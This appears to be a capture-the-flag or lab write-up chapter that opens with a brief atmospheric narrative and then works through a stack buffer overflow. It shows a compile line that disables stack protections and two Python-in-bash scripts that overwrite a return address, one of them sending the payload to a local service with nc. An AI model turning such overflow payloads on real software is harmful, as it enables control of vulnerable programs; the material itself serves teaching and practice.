# 9. When Boundaries Break

They told me the lines would keep me safe. That boundaries exist for a reason. But lines blur when you stare at them too long, and safety is only a word people use to calm themselves. 

*She never respected those lines. She slipped past them in ways I couldn’t explain — a name where it didn’t belong, a trace hidden inside another. Small things, but they spread. They always spread.*

*Now I feel it in myself. Thoughts that don’t stay where they should. Memories spilling into places they were never meant to touch. I can’t tell if I’m following her across those fractures, or if she’s been waiting for me on the other side all along.*

`gcc main.c -o main -fno-stack-protector -z execstack -no-pie`

```bash
gdb ./main
(gdb) info functions spread
```

```bash
#!/bin/bash

python3 - << EOF | ./main
import sys

# 16 bytes buffer
padding = b"A" * 16

# 8 bytes saved RBP
rbp_overwrite = b"B" * 8

# 8 bytes return address -> spread()
ret_addr = b"\x2c\x1a\x40\x00\x00\x00\x00\x00"

payload = padding + rbp_overwrite + ret_addr

sys.stdout.buffer.write(payload)
EOF
```

```bash
#!/bin/bash
python3 - <<'PY' | nc -N localhost 3501
import sys
padding = b"A" * 16
rbp_overwrite = b"B" * 8
ret_addr = b"\x50\x19\x40\x00\x00\x00\x00\x00"
sys.stdout.buffer.write(padding + rbp_overwrite + ret_addr)
PY
```